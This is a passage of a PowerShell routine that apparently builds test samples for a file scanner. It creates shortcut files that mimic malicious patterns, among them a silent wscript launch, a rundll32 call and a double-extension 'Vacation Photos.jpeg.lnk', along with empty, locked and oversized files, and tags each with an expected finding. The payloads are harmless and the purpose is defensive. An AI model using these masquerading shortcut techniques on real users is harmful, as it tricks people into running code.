        PcgInAdd $list $f 'F-LNK-01' 'caution' @{ }
    } catch { Write-Warning ('LNK-01b skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'script-runner.lnk'
        PcgInWriteBytes $f (New-PcgInLnkBytes -LocalTarget ($sys32 + 'wscript.exe') -Relative '' -Arguments '//B //Nologo helper.vbs' -Name '')
        PcgInAdd $list $f 'F-LNK-02' 'danger' @{ }
    } catch { Write-Warning ('LNK-02a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'control-panel-link.lnk'
        PcgInWriteBytes $f (New-PcgInLnkBytes -LocalTarget '' -Relative '..\..\Windows\System32\rundll32.exe' -Arguments 'shell32.dll,Control_RunDLL' -Name '')
        PcgInAdd $list $f 'F-LNK-02' 'danger' @{ }
    } catch { Write-Warning ('LNK-02b skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'console-link.lnk'
        PcgInWriteBytes $f (New-PcgInLnkBytes -LocalTarget '' -Relative '%ComSpec%' -Arguments '/c echo hello' -Name '')
        PcgInAdd $list $f 'F-LNK-02' 'danger' @{ }
    } catch { Write-Warning ('LNK-02c skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'Vacation Photos.jpeg.lnk'
        PcgInWriteBytes $f (New-PcgInLnkBytes -LocalTarget ($sys32 + 'notepad.exe') -Relative '' -Arguments '' -Name '')
        PcgInAdd $list $f 'F-EXT-01' 'danger' @{ }
    } catch { Write-Warning ('EXT-01e (lnk) skipped: ' + $_.Exception.Message) }

    # ---- F-HASH-01 / F-GEN-01 / F-GEN-02 ----------------------------------------------------------------------------------------------------------------
    try {
        $f = Join-Path $Dir 'plain-diary.txt'
        PcgInWriteText $f ('Today was a calm day.' + $cr)
        PcgInAdd $list $f 'F-HASH-01' 'info' @{ }
    } catch { Write-Warning ('HASH-01 skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'empty-report.docx'
        PcgInWriteBytes $f ([byte[]]@())
        PcgInAdd $list $f 'F-GEN-01' 'info' @{ }
    } catch { Write-Warning ('GEN-01a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'locked-notes.txt'
        PcgInWriteText $f ('content that stays locked by the generator process' + $cr)
        $fs = New-Object System.IO.FileStream($f, [System.IO.FileMode]::Open, [System.IO.FileAccess]::Read, [System.IO.FileShare]::None)
        [void]$script:PcgInHeld.Add($fs)
        PcgInAdd $list $f 'F-GEN-01' 'info' @{ }
    } catch { Write-Warning ('GEN-01b (locked) skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'long-lecture-notes.txt'
        $sb = New-Object System.Text.StringBuilder
        for ($i = 0; $i -lt 6000; $i++) { [void]$sb.Append(('Line {0:0000}: ordinary lecture note text for the sample file.' -f $i)).Append("`r`n") }
        PcgInWriteText $f $sb.ToString()
        PcgInAdd $list $f 'F-GEN-02' 'info' @{ MaxReadBytes = [long]65536 }
    } catch { Write-Warning ('GEN-02a skipped: ' + $_.Exception.Message) }
    try {
        $f = Join-Path $Dir 'many-names.zip'
        New-PcgInBigZip -Path $f -Count 20050
        PcgInAdd $list $f 'F-GEN-02' 'info' @{ }
    } catch { Write-Warning ('GEN-02b skipped: ' + $_.Exception.Message) }

    return $list.ToArray()
}
